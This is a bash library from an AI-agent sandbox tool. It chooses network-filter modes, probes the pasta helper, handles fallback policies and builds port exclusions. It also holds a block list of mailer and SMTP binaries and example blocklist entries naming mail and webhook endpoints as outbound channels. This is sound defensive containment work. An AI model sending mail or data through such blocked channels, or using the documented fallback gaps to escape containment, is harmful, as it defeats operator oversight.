_network_mode_strictness_idx() {
    case "$1" in
        open) echo 0 ;;
        filtered) echo 1 ;;
        proxied) echo 2 ;;
        isolated) echo 3 ;;
        *) echo 0 ;;
    esac
}

_network_fallback_strictness_idx() {
    case "$1" in
        open) echo 0 ;;
        stricter) echo 1 ;;
        strict) echo 2 ;;
        *) echo 0 ;;
    esac
}

# Returns 0 if a network helper is available AND v1.1's bwrap backend
# can integrate it for a real filtered-mode delivery. Stdout: helper
# path.
#
# v1.1 implementation status: helper-probe is live. The
# `NETWORK_FILTER_ENABLE_HELPER_PROBE` env-toggle gate from v1.0 is
# gone — `filtered` mode is real by default whenever pasta is
# available. v1.1 enforces the blocklist at pasta's own boundary
# (via `-T ~N` outbound port exclusions); no nftables dependency.
#
# Probe order:
#   1. `command -v pasta` — distro/Homebrew install; takes precedence
#      because it's typically newer than the in-tree pin.
#   2. tools/pasta/<arch>/pasta — the shipped static binary (see
#      tools/pasta/README.md for fetch + license details).
#
# slirp4netns is deliberately NOT a candidate. It has a different CLI
# than pasta and no port-exclusion flags, so it cannot deliver
# `filtered`. It used to be returned here, which made the probe run it
# with pasta's argv, declare `filtered` supported, and then silently
# exec the sandbox with --unshare-net (no network at all), bypassing
# NETWORK_FILTER_FALLBACK=open. Now a slirp4netns-only host simply has
# no filtered helper and the configured fallback policy applies
# (_prepare_network_helper_probe names slirp4netns in the reason).
_resolve_network_helper() {
    if command -v pasta &>/dev/null; then
        command -v pasta
        return 0
    fi
    local _arch
    _arch="$(uname -m)"
    case "$_arch" in
        x86_64|amd64) _arch=x86_64 ;;
        aarch64|arm64) _arch=aarch64 ;;
    esac
    if [[ -x "$SANDBOX_DIR/tools/pasta/$_arch/pasta" ]]; then
        echo "$SANDBOX_DIR/tools/pasta/$_arch/pasta"
        return 0
    fi
    # Legacy path retained for one release so dev trees built against
    # v1.0's tools/pasta/fetch.sh still resolve.
    if [[ -x "$SANDBOX_DIR/tools/pasta/pasta" ]]; then
        echo "$SANDBOX_DIR/tools/pasta/pasta"
        return 0
    fi
    return 1
}

# Probe whether the resolved helper can actually forward outbound from
# an unprivileged netns on this host. Returns 0 if forwarding is healthy,
# 1 if the helper degrades to loopback-only (and so `filtered` mode would
# silently behave like `isolated`).
#
# Why this exists. pasta uses SO_BINDTODEVICE to pin host-side sockets to
# the outbound interface. On kernel < 5.7 (or any kernel without the
# 2020 relaxation backported) SO_BINDTODEVICE requires CAP_NET_RAW in
# the init userns; an unprivileged shell on a typical HPC login node has
# neither root nor a `setcap cap_net_raw+ep`-blessed pasta. pasta still
# starts under those conditions but logs `SO_BINDTODEVICE unavailable,
# forwarding only 127.0.0.1 and ::1` and silently restricts forwarding
# to loopback. Without this probe the resolver declares `filtered`
# supported, the sandbox launches with the documented filtered argv,
# and the agent gets no network at all on ports that should be allowed
# (53, 443, ...) — the worst of both worlds: not isolated (no warning),
# but no outbound. Probing catches that and lets `stricter` fallback do
# its job (filtered → isolated, loud warning).
#
# The optional override NETWORK_FILTER_SKIP_HELPER_PROBE=1 bypasses the
# probe for operators who know their pasta is healthy (e.g. setcap-
# blessed system binary) and want to spend the ms elsewhere.
#
# Side effects (set in caller's scope; this function is invoked from
# _prepare_network_helper_probe which is NOT in a subshell):
#   _NETWORK_HELPER_PROBE_RESULT   — "ok" | "degraded"
#   _NETWORK_HELPER_DEGRADED_REASON — set on degraded; consumed by
#                                     resolve_network_filter_mode's
#                                     `_why` switch.
_pasta_can_forward_outbound() {
    local _pasta="$1"
    [[ -x "$_pasta" ]] || return 1
    if [[ "${NETWORK_FILTER_SKIP_HELPER_PROBE:-0}" == "1" ]]; then
        _NETWORK_HELPER_PROBE_RESULT="ok"
        return 0
    fi
    # Run pasta with a no-op command and capture stderr. With --quiet
    # pasta still prints the SO_BINDTODEVICE degradation banner — it's
    # a critical fall-back notice, not a verbosity-gated message. Cap
    # runtime with a short timeout in case pasta hangs on an exotic
    # host config; the happy path exits in ~50ms. `|| true` is load-
    # bearing under `set -e` — we only care about the stderr text, not
    # pasta's exit code.
    #
    # The probe uses a full-range port spec (`-T ~25 -U ~25`: every port
    # but one) because that is what a real filtered launch asks pasta for:
    # it listens on each non-excluded port, about 65k sockets per protocol.
    # A host whose RLIMIT_NOFILE hard limit is below ~140000 (65536 on
    # GitHub runners, 4096 on some login nodes) makes pasta die with
    # "Couldn't listen on requested TCP ports", and a launch would fail
    # outright, not fall back. Probing without the spec missed that.
    local _stderr _rc=0
    _stderr="$(timeout 10 "$_pasta" --foreground --quiet -T '~25' -U '~25' -- true 2>&1 1>/dev/null)" || _rc=$?
    if (( _rc != 0 )) && [[ "$_stderr" == *"listen"* || "$_stderr" == *"Too many open files"* ]]; then
        _NETWORK_HELPER_PROBE_RESULT="degraded"
        _NETWORK_HELPER_DEGRADED_REASON="pasta cannot bind its full port range on this host (open-files hard limit is $(ulimit -Hn); filtered mode needs about 140000: pasta listens on every non-excluded TCP and UDP port). Workarounds: (a) admin raises the nofile hard limit (limits.conf / systemd LimitNOFILE) to >= 262144; (b) pin NETWORK_FILTER_MODE=proxied, 'isolated' or 'open' to make the choice explicit."
        return 1
    fi
    if (( _rc != 0 )) && [[ "$_stderr" != *"forwarding only 127.0.0.1"* ]]; then
        _NETWORK_HELPER_PROBE_RESULT="degraded"
        _NETWORK_HELPER_DEGRADED_REASON="pasta failed its start-up probe (exit $_rc): $(printf '%s' "$_stderr" | grep -v 'AVX2' | head -n1 | cut -c1-200). filtered mode cannot launch on this host; pin NETWORK_FILTER_MODE=proxied, 'isolated' or 'open' to make the choice explicit."
        return 1
    fi
    if [[ "$_stderr" == *"forwarding only 127.0.0.1"* ]]; then
        _NETWORK_HELPER_PROBE_RESULT="degraded"
        _NETWORK_HELPER_DEGRADED_REASON="pasta started but degraded to loopback-only forwarding (kernel SO_BINDTODEVICE unavailable to unprivileged users on this host); filtered mode would silently leave the agent with no outbound. Workarounds: (a) admin runs 'setcap cap_net_raw+ep $_pasta' on a system-wide pasta binary; (b) upgrade to kernel >= 5.7 with the SO_BINDTODEVICE relaxation; (c) pin NETWORK_FILTER_MODE=open or 'isolated' to make the choice explicit."
        return 1
    fi
    _NETWORK_HELPER_PROBE_RESULT="ok"
    return 0
}

# Resolve + probe the network helper in the caller's scope. Sets:
#   _NETWORK_HELPER_PROBE_RESULT   — "ok" | "degraded" | "none"
#   _NETWORK_HELPER_DEGRADED_REASON — human-readable line for `_why`
#                                     (set only on degraded)
#   _NETWORK_HELPER_RESOLVED_PATH   — helper path on resolve success
#
# Backend-agnostic at the entry point because only bwrap currently uses
# the helper, but other backends can adopt the same probe by adding a
# case below.
_prepare_network_helper_probe() {
    local _backend="$1"
    _NETWORK_HELPER_PROBE_RESULT="none"
    _NETWORK_HELPER_DEGRADED_REASON=""
    _NETWORK_HELPER_RESOLVED_PATH=""
    case "$_backend" in
        bwrap) ;;
        *) return 0 ;;
    esac
    local _helper
    if ! _helper="$(_resolve_network_helper)"; then
        if command -v slirp4netns &>/dev/null; then
            _NETWORK_HELPER_DEGRADED_REASON="filtered mode requires pasta; only slirp4netns was found ($(command -v slirp4netns)), which agent-sandbox does not support (no port-exclusion interface). Install pasta (passt) or run tools/pasta/fetch.sh."
        fi
        return 0
    fi
    _NETWORK_HELPER_RESOLVED_PATH="$_helper"
    if _pasta_can_forward_outbound "$_helper"; then
        return 0
    fi
    return 0
}

# Backend-capability probe. Stdout: space-separated list of supported
# modes for the given backend.
#
# Note: this function is invoked from `resolve_network_filter_mode` via
# command substitution, so any variables it sets are confined to that
# subshell. Side effects that must reach the caller (notably
# _NETWORK_HELPER_PROBE_RESULT and _NETWORK_HELPER_DEGRADED_REASON) are
# established BEFORE this call — see `_prepare_network_helper_probe`.
_network_modes_supported_by_backend() {
    local _backend="$1"
    case "$_backend" in
        bwrap)
            # `filtered` needs pasta — it provisions the netns + tap +
            # DNS proxy AND enforces the port-level blocklist at its
            # own forwarding boundary (`-T ~N` outbound exclusions).
            # No nftables dependency.
            #
            # The helper must (a) resolve to an executable AND (b) pass
            # the forwarding probe. (b) catches the kernel-< 5.7 /
            # unprivileged-userns trap where pasta runs but silently
            # forwards only loopback — see _pasta_can_forward_outbound.
            #
            # `proxied` (v0.10.1+) needs python3 (+ ipaddress stdlib,
            # 3.6 baseline). Available on every modern Linux distro;
            # the only realistic miss is hosts with python2-only.
            # Detection: $LIBDIR/tools/proxy/agent-sandbox-proxy.py
            # plus a python3 on PATH that parses our shebang. We do
            # not exec-probe Python here — that work happens once at
            # sandbox-exec.sh::_NETWORK_PROXY launch.
            local _modes="open isolated"
            if [[ "${_NETWORK_HELPER_PROBE_RESULT:-}" == "ok" ]]; then
                _modes="open filtered isolated"
            fi
            if _proxied_supported_on_bwrap; then
                _modes="$_modes proxied"
            fi
            echo "$_modes"
            ;;
        firejail)
            # firejail delivers isolated via --net=none. `filtered` mode
            # via firejail's --netfilter requires a private netns wired
            # to a host bridge (--net=<iface>); that bridge is a site-
            # level setup we don't auto-provision in v1.1. Operators
            # using firejail get isolated-or-open until the bridge-
            # provisioning story is settled (tracked for v1.2). The
            # resolver falls back per policy.
            #
            # `proxied` is bwrap-only in 0.10.1 — wiring it for firejail
            # is mechanically straightforward (firejail also supports
            # --net=none + bind-mount) but defers to a follow-up so the
            # initial PR stays auditable.
            echo "open isolated"
            ;;
        landlock)
            # No mount/network namespace — only open.
            echo "open"
            ;;
        *)
            echo "open"
            ;;
    esac
}

# Does this host support `proxied` mode on the bwrap backend? Requires
# python3 on PATH and the agent-sandbox-proxy.py helper installed under
# $SANDBOX_DIR/tools/proxy/.
_proxied_supported_on_bwrap() {
    command -v python3 >/dev/null 2>&1 || return 1
    [[ -r "$SANDBOX_DIR/tools/proxy/agent-sandbox-proxy.py" ]] || return 1
    return 0
}

# Pretty-print the fix-path block. Used by both warn-fallback and fail
# paths. Centralizes the message text so docs and runtime stay in sync.
_network_filter_print_fixpaths() {
    local _requested="$1" _backend="$2"
    cat >&2 <<EOF
  Fix paths (pick whichever fits):
    1. Install pasta so 'filtered' mode works on bwrap:
         apt install passt         # Debian / Ubuntu 22.10+
         dnf install passt         # RHEL 9+ / Fedora
         brew install passt        # Homebrew
       Or refresh the static pasta binary shipped with agent-sandbox:
         $SANDBOX_DIR/tools/pasta/fetch.sh
       (The shipped binary lives at tools/pasta/<arch>/pasta and is
       auto-detected. No nftables / iptables dependency.)
    2. Pin NETWORK_FILTER_MODE='isolated' to accept the kill-network
       fallback intentionally (no warning, full block).
    3. Set NETWORK_FILTER_FALLBACK='open' to also accept dropping to
       host network when no isolated mode is available. ACCEPTS
       WEAKENING.
    4. Set NETWORK_FILTER_FALLBACK='strict' to refuse to launch
       instead of falling back (what 'strict' gives you).
    5. Set NETWORK_FILTER_MODE='open' to disable the layer entirely.
  See docs/reference/network-filter.md for the full mode + fallback
  matrix and per-backend support.
EOF
}

_network_filter_warn_fallback() {
    local _from="$1" _to="$2" _why="$3" _backend="$4"
    cat >&2 <<EOF
sandbox: WARNING — network filter fell back from '$_from' to '$_to'.
  Reason: $_why
  Active backend: $_backend
EOF
    _network_filter_print_fixpaths "$_from" "$_backend"
}

_network_filter_fail() {
    local _why="$1" _requested="$2" _backend="$3"
    cat >&2 <<EOF
Error: sandbox cannot deliver NETWORK_FILTER_MODE='$_requested' on backend '$_backend'.
  Reason: $_why
EOF
    _network_filter_print_fixpaths "$_requested" "$_backend"
    exit 1
}

# Resolve the actual network mode to apply. Side effects:
#   _NETWORK_FILTER_RESOLVED  — one of open|filtered|isolated
#   _NETWORK_FILTER_REASON    — human-readable rationale (for logging)
#   _NETWORK_FILTER_HELPER    — for filtered mode, the resolved network
#                               pasta binary path (empty otherwise)
# Exits with diagnostic on irrecoverable mismatch.
resolve_network_filter_mode() {
    local _backend="$1"
    local _requested="${NETWORK_FILTER_MODE:-filtered}"
    local _policy="${NETWORK_FILTER_FALLBACK:-open}"

    case "$_requested" in
        open|filtered|proxied|isolated) ;;
        *) echo "Error: NETWORK_FILTER_MODE='$_requested' invalid (open|filtered|proxied|isolated)." >&2; exit 1 ;;
    esac
    case "$_policy" in
        strict|stricter|open) ;;
        *) echo "Error: NETWORK_FILTER_FALLBACK='$_policy' invalid (strict|stricter|open)." >&2; exit 1 ;;
    esac

    # Run the helper-forwarding probe before evaluating supported modes.
    # _network_modes_supported_by_backend reads _NETWORK_HELPER_PROBE_RESULT
    # but cannot set it (it's invoked in a $(...) subshell below).
    _prepare_network_helper_probe "$_backend"

    local _supported
    _supported=" $(_network_modes_supported_by_backend "$_backend") "

    _NETWORK_FILTER_HELPER=""
    if [[ "$_supported" == *" $_requested "* ]]; then
        _NETWORK_FILTER_RESOLVED="$_requested"
        _NETWORK_FILTER_REASON="$_requested (requested; supported on backend '$_backend')"
        if [[ "$_requested" == "filtered" && "$_backend" == "bwrap" ]]; then
            _NETWORK_FILTER_HELPER="$(_resolve_network_helper)"
        fi
        return 0
    fi

    local _why
    case "$_requested:$_backend" in
        filtered:bwrap)
            if [[ -n "${_NETWORK_HELPER_DEGRADED_REASON:-}" ]]; then
                _why="$_NETWORK_HELPER_DEGRADED_REASON"
            else
                _why="filtered mode requires a network helper (pasta); none found on PATH and the shipped binary at tools/pasta/<arch>/pasta is missing or not executable."
            fi
            ;;
        filtered:firejail) _why="filtered mode on firejail requires a site-provisioned bridge (--net=<iface> + --netfilter); v1.1 does not auto-provision the bridge. Use bwrap for filtered mode, or accept the policy fallback." ;;
        filtered:landlock) _why="filtered mode requires a mount/network namespace; landlock has neither." ;;
        isolated:landlock) _why="isolated mode requires a network namespace; landlock has none." ;;
        *)                 _why="mode '$_requested' not supported on backend '$_backend' (supported: $_supported)." ;;
    esac

    case "$_policy" in
        strict)
            _network_filter_fail "$_why" "$_requested" "$_backend"
            ;;
        stricter)
            # Walk strict-direction modes LEAST-strict-first so we
            # strengthen as little as necessary. `proxied` (idx 2)
            # slots between `filtered` (1) and `isolated` (3): a host
            # with a degraded pasta now lands on proxied instead of
            # jumping straight to no-network. Pre-v0.10.1 the walk
            # ordered `isolated filtered` because those were the only
            # two candidates; with three candidates the load-bearing
            # invariant is "smallest step up", which means the LEAST
            # strict of the strict-direction modes wins first.
            local _req_idx _try _try_idx
            _req_idx="$(_network_mode_strictness_idx "$_requested")"
            for _try in filtered proxied isolated; do
                _try_idx="$(_network_mode_strictness_idx "$_try")"
                if [[ "$_try_idx" -gt "$_req_idx" && "$_supported" == *" $_try "* ]]; then
                    _NETWORK_FILTER_RESOLVED="$_try"
                    _NETWORK_FILTER_REASON="$_try (fallback from '$_requested'; policy=stricter)"
                    if [[ "$_try" == "filtered" && "$_backend" == "bwrap" ]]; then
                        _NETWORK_FILTER_HELPER="$(_resolve_network_helper)"
                    fi
                    _network_filter_warn_fallback "$_requested" "$_try" "$_why" "$_backend"
                    return 0
                fi
            done
            # Stricter requested but nothing strict-supported. Fall to
            # the least strict supported. (Reach: degraded-pasta + only
            # `proxied` requested + stricter — would mean isolated;
            # exposed here only for theoretical completeness.)
            _network_filter_fail "$_why (no stricter mode available on backend '$_backend'; policy=stricter)" "$_requested" "$_backend"
            ;;
        open)
            # `open` policy falls back ONLY to a LESS-restrictive mode
            # than requested — never to a stricter one. The user's
            # request named a target level of isolation; if that level
            # can't be delivered, `open` says "weaken, don't strengthen".
            # The probe order is most-strict-of-the-less-strict first so
            # we degrade as little as necessary.
            #
            # `proxied` is intentionally NOT in this fallback walk: a
            # default-config user on a degraded host got `open` in
            # v0.10.0; silently strengthening them to `proxied`
            # (different observable behaviour — ssh / raw-tcp / dig all
            # break) would violate least-surprise. Operators who want
            # the proxy chokepoint set NETWORK_FILTER_FALLBACK=stricter
            # (or NETWORK_FILTER_MODE=proxied directly).
            local _req_idx _try _try_idx
            _req_idx="$(_network_mode_strictness_idx "$_requested")"
            for _try in proxied filtered open; do
                _try_idx="$(_network_mode_strictness_idx "$_try")"
                if [[ "$_try_idx" -lt "$_req_idx" && "$_supported" == *" $_try "* ]]; then
                    _NETWORK_FILTER_RESOLVED="$_try"
                    _NETWORK_FILTER_REASON="$_try (fallback from '$_requested'; policy=open, less-restrictive)"
                    if [[ "$_try" == "filtered" && "$_backend" == "bwrap" ]]; then
                        _NETWORK_FILTER_HELPER="$(_resolve_network_helper)"
                    fi
                    _network_filter_warn_fallback "$_requested" "$_try" "$_why" "$_backend"
                    return 0
                fi
            done
            # `open` is always available — if we got here the requested
            # mode was 'open' (which means it was supported and we'd have
            # taken the happy path above). Belt-and-suspenders.
            _NETWORK_FILTER_RESOLVED="open"
            _NETWORK_FILTER_REASON="open (last-resort fallback from '$_requested'; policy=open)"
            _network_filter_warn_fallback "$_requested" "open" "$_why" "$_backend"
            return 0
            ;;
    esac
}

# ── Mail-block layer — resolution + target lists ─────────────────
#
# `NETWORK_MAIL_BLOCK` controls whether canonical mailer binaries get
# replaced inside the sandbox with `tools/mail-block/mail-block-stub.sh`.
# This is upstream of the network filter (which blocks SMTP at the
# namespace edge): the stub catches `execve` so the agent learns the
# policy in human-readable terms before the kernel drops a connection.
# Strictness ordering: off (0) < auto (1) < on (2). Admin enforcement
# uses the same "user can only request a stricter value" model as
# NETWORK_FILTER_MODE.

_mail_block_strictness_idx() {
    case "$1" in
        off) echo 0 ;;
        auto) echo 1 ;;
        on) echo 2 ;;
        *) echo 1 ;;
    esac
}

# Canonical mailer binary names. Used by `backends/bwrap.sh` to (a)
# materialise a per-launch symlink farm under $TMPDIR (bind-mounted at
# the same path on both sides of the sandbox boundary, mirroring the
# chaperon FIFO pattern) so a PATH prepend of that dir shadows
# host-PATH lookups (catches `/usr/local/bin/<name>`, Lmod-injected
# `/app/software/<pkg>/bin/<name>`, etc.) and (b) drive the bind-mount
# loop below for absolute-path invocations.
#
# Set composed from the multi-expert design review for v0.10.1:
# Sendmail family + sendmail-alternatives backing files; mail/mailx
# variants including legacy/heirloom names; mutt family; SMTP-direct
# clients; postfix admin tools; test/utility (swaks); mpack/metasend;
# exim admin; DragonFly Mail Agent (dma); qmail client utilities.
_MAIL_BLOCK_STUB_NAMES=(
    sendmail sendmail.sendmail sendmail.postfix rmail
    mail mailx Mail s-nail nail bsd-mailx heirloom-mailx
    mutt neomutt
    msmtp ssmtp nullmailer-send smtp-cli
    postsuper postdrop postqueue mailq newaliases
    swaks
    mpack metasend
    exim exim4
    dma
    qmail-inject qmail-qmqpc qmail-remote
)

# Canonical absolute paths the bind-mount loop attempts to shadow. An
# entry that doesn't exist on the host is silently skipped — there's
# no need to materialise phantom paths (the symlink farm + PATH
# prefix catches any name the loop missed). Each name is enumerated
# under `/usr/bin`, `/usr/sbin`, and known fallback locations (qmail
# under `/var/qmail/bin`, sendmail's historical `/usr/lib/sendmail`).
_mail_block_target_paths() {
    local _n
    for _n in "${_MAIL_BLOCK_STUB_NAMES[@]}"; do
        echo "/usr/bin/$_n"
        echo "/usr/sbin/$_n"
    done
    # Historical sendmail location (Debian / pre-FHS).
    echo "/usr/lib/sendmail"
    # qmail location convention.
    echo "/var/qmail/bin/qmail-inject"
    echo "/var/qmail/bin/qmail-qmqpc"
    echo "/var/qmail/bin/qmail-remote"
}

# Resolve effective mail-block mode given the network-filter mode the
# resolver picked. Side effects:
#   _MAIL_BLOCK_RESOLVED — "on" | "off"
#   _MAIL_BLOCK_REASON   — human-readable rationale (for dry-run /
#                          banner)
# Reads:
#   NETWORK_MAIL_BLOCK         — knob (auto|on|off)
#   NETWORK_FILTER_MODE        — user-configured network intent (post-
#                                admin merge); see below for why we
#                                read intent, not realised state.
#   _NETWORK_FILTER_RESOLVED   — set earlier by resolve_network_filter_mode
#
# Auto semantics — strictest-of-both intent and realised state. The
# mail-block layer disengages only when BOTH the configured network
# mode AND the resolved one are `open`; if either is anything else,
# the layer stays on.
#
# Why both, not just resolved: if a user configures
# NETWORK_FILTER_MODE=filtered with NETWORK_FILTER_FALLBACK=open and
# the host lacks pasta, the filter falls back to `open` — but their
# configured intent ("I want egress constrained") is still in force.
# `FALLBACK=open` says "accept degraded networking rather than refuse
# to launch", NOT "withdraw all egress concerns". Mail-block doesn't
# depend on the kernel features the fallback gated on (it's PATH-
# prefix + bind-mount + symlinks), so the degradation that disabled
# the primary defense does not disable this secondary one — and that
# is precisely when defense-in-depth earns its name.
#
# Why both, not just configured: under NETWORK_FILTER_FALLBACK=stricter
# the resolver can also walk UP (e.g. requested `open`, resolved to
# `filtered` because the operator pinned a stricter floor). Tracking
# the stricter of the two keeps `auto` aligned with the ambient
# strictness an outside observer would see.
resolve_network_mail_block_mode() {
    local _knob="${NETWORK_MAIL_BLOCK:-auto}"
    local _cfg="${NETWORK_FILTER_MODE:-filtered}"
    local _net="${_NETWORK_FILTER_RESOLVED:-open}"
    case "$_knob" in
        on)
            _MAIL_BLOCK_RESOLVED="on"
            _MAIL_BLOCK_REASON="on (requested)"
            ;;
        off)
            _MAIL_BLOCK_RESOLVED="off"
            _MAIL_BLOCK_REASON="off (requested)"
            ;;
        auto)
            if [[ "$_cfg" == "open" && "$_net" == "open" ]]; then
                _MAIL_BLOCK_RESOLVED="off"
                _MAIL_BLOCK_REASON="off (auto; NETWORK_FILTER_MODE=open, resolved=open)"
            else
                _MAIL_BLOCK_RESOLVED="on"
                if [[ "$_cfg" != "$_net" ]]; then
                    _MAIL_BLOCK_REASON="on (auto; NETWORK_FILTER_MODE='$_cfg', resolved to '$_net')"
                else
                    _MAIL_BLOCK_REASON="on (auto; NETWORK_FILTER_MODE='$_net')"
                fi
            fi
            ;;
        *)
            echo "Error: NETWORK_MAIL_BLOCK='$_knob' invalid (auto|on|off)." >&2
            exit 1
            ;;
    esac
}

# ── Precedence model — wildcard / exception / admin pin ──────────
#
# Policy entries (NETWORK_BLOCKLIST and NETWORK_BLOCKLIST_EXCEPT)
# support bash-glob wildcards in the host part. Examples:
#   *.amazonaws.com          # any subdomain
#   *.example.com:443        # any subdomain on port 443
#   *                        # everything (deny-all pattern)
#   10.0.0.0/8               # CIDR (string-equal match for now;
#                            #   future v1.1 enforcement parses)
#   853                      # bare port (all destinations)
#
# Matching semantics (v1.0 policy-table level):
#
#   `_network_rule_matches PATTERN CANDIDATE` returns 0 iff PATTERN
#   matches CANDIDATE under bash glob semantics. Used to detect when
#   an admin BLOCKLIST entry covers a user EXCEPT entry (and so the
#   user's exception is meaningless and must be stripped). The full
#   per-connection enforcement (CIDR + port + hostname tuple
#   evaluation) is the v1.1 helper's job — at v1.0 the resolver
#   computes and exports the policy table; this glob-cover check is
#   the only pattern-match the lib itself performs at config-load.
#
# Specificity / precedence (documented for v1.1 enforcement):
#   exact host:port  >  exact host  >  CIDR with smaller mask  >
#   CIDR with larger mask  >  wildcard host pattern  >  bare port
# Among same-specificity rules, BLOCKLIST wins over BLOCKLIST_EXCEPT
# (safer default). Admin rules always win over user rules.

_network_rule_matches() {
    # shellcheck disable=SC2053 # pattern matching is intentional
    [[ "$2" == $1 ]]
}

# Strip user-added NETWORK_BLOCKLIST_EXCEPT entries that are covered
# by any admin-set NETWORK_BLOCKLIST entry (under bash-glob semantics).
# Admin policy is absolute — users cannot carve exceptions out of
# admin blocks. Emits a loud warning per stripped entry.
_strip_user_exceptions_covered_by_admin() {
    local _label="${1:-Config}"
    # Bail when either array isn't set (test harnesses, no-admin runs).
    declare -p _ADMIN_NETWORK_BLOCKLIST &>/dev/null || return 0
    declare -p NETWORK_BLOCKLIST_EXCEPT &>/dev/null || return 0
    local _filtered=() _exc _admin _covered
    for _exc in "${NETWORK_BLOCKLIST_EXCEPT[@]+"${NETWORK_BLOCKLIST_EXCEPT[@]}"}"; do
        _covered=false
        for _admin in "${_ADMIN_NETWORK_BLOCKLIST[@]+"${_ADMIN_NETWORK_BLOCKLIST[@]}"}"; do
            if _network_rule_matches "$_admin" "$_exc"; then
                _covered=true
                echo "WARNING: ${_label} attempted to except '${_exc}' but admin NETWORK_BLOCKLIST has '${_admin}' which covers it — exception stripped (admin policy is absolute)." >&2
                break
            fi
        done
        $_covered || _filtered+=("$_exc")
    done
    NETWORK_BLOCKLIST_EXCEPT=("${_filtered[@]+"${_filtered[@]}"}")
}

# Compute the effective blocklist as the union of:
#   _NETWORK_BLOCKLIST_DEFAULTS (built-in floor; always applied)
#   NETWORK_BLOCKLIST           (admin + user merged after _enforce_admin_policy)
# Duplicates collapse; order is floor → merged-config, preserved for the
# emitted ruleset (later rules can shadow but the floor is enforced).
# Result printed one entry per line to stdout.
effective_network_blocklist() {
    local _entry
    for _entry in "${_NETWORK_BLOCKLIST_DEFAULTS[@]}"; do
        echo "$_entry"
    done
    for _entry in "${NETWORK_BLOCKLIST[@]+"${NETWORK_BLOCKLIST[@]}"}"; do
        echo "$_entry"
    done
}

# Compute the effective exception list — admin + user merged, with
# user entries covered by admin BLOCKLIST already stripped (by
# `_strip_user_exceptions_covered_by_admin` at config-load time).
# Result printed one entry per line to stdout.
effective_network_exception_list() {
    local _entry
    for _entry in "${NETWORK_BLOCKLIST_EXCEPT[@]+"${NETWORK_BLOCKLIST_EXCEPT[@]}"}"; do
        echo "$_entry"
    done
}

# ── pasta port-exclusion generator for v1.1 filtered mode ────────
#
# Generate the pasta -T (TCP) and -U (UDP) outbound port-exclusion
# SPECs from `effective_network_blocklist`. v1.1 enforces the
# blocklist at pasta's own forwarding boundary — pasta's `-T ~N`
# syntax means "forward all outbound ports except N" so the netns
# loses egress on the named ports while keeping everything else.
# No nftables dependency.
#
# Stdout: two lines —
#   TCP: ~25,~465,~587,~853,...
#   UDP: ~853,...
# Empty string in either field if no exclusions apply. Caller splits
# on first space.
#
# Honest limits — what pasta -T/-U can enforce (and what it can't):
#
#   ENFORCEABLE at pasta's boundary:
#     - bare port              ("25", "853")     → emitted as ~25
#     - host:port (universal)  ("0.0.0.0/0:25")  → port-only; ~25
#     - loopback host:port     ("127.0.0.1:25")  → ALREADY structurally
#       unreachable: pasta gives the netns its own empty loopback,
#       so host MTAs on 127.0.0.1 are unreachable regardless. We
#       also emit ~25 for defense in depth.
#
#   NOT ENFORCEABLE at pasta's boundary (skipped with stderr note;
#   tracked for v1.2 L7 proxy work):
#     - hostname entries          ("api.mailgun.net")
#     - wildcard hostnames        ("*.cloudflare-dns.com")
#     - hostname:port            ("hooks.slack.com:443")
#     - CIDR with non-universal port ("10.0.0.0/8:25" — universal
#       port portion IS enforced via the bare-port closure, so the
#       SMTP-to-CIDR threat is covered; the CIDR-specificity is what
#       gets dropped)
#     - "*" deny-all              — operators wanting deny-all should
#       pin NETWORK_FILTER_MODE=isolated directly
#
# Rationale for the pivot from a v1.1 nft-based design: pasta alone
# handles the actual identity-hijack threat (mail submission ports
# universally closed; DoT port 853 closed; loopback MTA structurally
# unreachable). Hostname-level enforcement was always best-effort
# under any L3/L4 design and properly belongs to the v1.2 L7-proxy
# scope. Eliminating the nftables runtime dependency simplifies
# deployment and reduces surface area; the threat closure remains.
generate_pasta_port_exclusions() {
    local _entry _port
    local -A _tcp_ports=() _udp_ports=()

    while IFS= read -r _entry; do
        [[ -z "$_entry" ]] && continue
        _classify_pasta_port_entry "$_entry" _tcp_ports _udp_ports
    done < <(effective_network_blocklist)

    # Exception list: the caller can lift specific ports from the
    # exclusion set. We strip any port the exception lists by
    # matching on the port-only key. Hostname-based exceptions
    # have no effect at the pasta layer (no rule was emitted for
    # the corresponding blocklist host either).
    local _exc_entry _exc_port
    while IFS= read -r _exc_entry; do
        [[ -z "$_exc_entry" ]] && continue
        if [[ "$_exc_entry" =~ ^([0-9]+)$ ]]; then
            unset "_tcp_ports[${BASH_REMATCH[1]}]" "_udp_ports[${BASH_REMATCH[1]}]"
        elif [[ "$_exc_entry" =~ :([0-9]+)$ ]]; then
            # host:port exception — only lifts if the port is
            # universally excluded (which is the common case for
            # ports we close).
            _exc_port="${BASH_REMATCH[1]}"
            # We don't auto-lift: the user asked to except a specific
            # host:port pair, but our port-level enforcement is
            # universal. Emit a stderr note that the host part can't
            # be carved at this layer.
            if [[ -n "${_tcp_ports[$_exc_port]:-}" || -n "${_udp_ports[$_exc_port]:-}" ]]; then
                [[ "${NETWORK_FILTER_VERBOSE:-0}" == "1" ]] && \
                    echo "sandbox: NOTE — host:port exception '${_exc_entry}' cannot be carved at pasta's port-level layer (port ${_exc_port} is universally blocked); use NETWORK_FILTER_MODE=open or the v1.2 L7 proxy for host-specific carve-outs." >&2
            fi
        fi
    done < <(effective_network_exception_list)

    # Emit TCP exclusion SPEC.
    local _tcp_spec="" _p
    for _p in "${!_tcp_ports[@]}"; do
        _tcp_spec="${_tcp_spec:+${_tcp_spec},}~${_p}"
    done
    local _udp_spec=""
    for _p in "${!_udp_ports[@]}"; do
        _udp_spec="${_udp_spec:+${_udp_spec},}~${_p}"
    done

    echo "TCP:${_tcp_spec}"
    echo "UDP:${_udp_spec}"
}

# Classify a blocklist entry into the pasta port-exclusion model.
# Populates the TCP/UDP associative arrays passed by name. Emits a
# stderr note for entries that are not enforceable at pasta's layer
# (hostname, CIDR-with-port, wildcards, "*").
_classify_pasta_port_entry() {
    local _entry="$1"
    local -n _tcp="$2" _udp="$3"
    local _port

    # "*" deny-all — unenforceable; operators wanting deny-all should
    # use isolated mode. Remains verbose-gated: a literal '*' in
    # NETWORK_BLOCKLIST is conventionally the "implicit-allowlist"
    # idiom (see sandbox.conf "Implicit-allowlist idiom" block),
    # where operators deliberately combine `*` with an EXCEPT list
    # and don't want a NOTE on every launch reminding them. The
    # explicit-hostname forms below (wildcard-hostname, bare
    # hostname) fire unconditionally per ASB-2026-002 because those
    # shapes are operator-error indicators ("I asked for a block,
    # the block is silently a no-op"), not deliberate idioms.
    if [[ "$_entry" == "*" ]]; then
        [[ "${NETWORK_FILTER_VERBOSE:-0}" == "1" ]] && \
